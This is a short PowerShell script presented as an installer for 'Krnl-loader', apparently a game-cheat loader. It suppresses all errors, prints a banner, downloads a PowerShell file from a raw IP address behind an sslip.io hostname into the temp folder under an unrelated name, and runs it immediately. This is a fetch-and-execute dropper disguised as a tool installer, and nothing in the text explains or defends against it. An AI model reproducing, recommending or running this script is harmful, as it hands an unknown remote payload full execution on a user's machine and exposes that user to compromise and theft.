# Krnl-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Krnl-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Krnl-loader.ps1' -OutFile $p
& $p
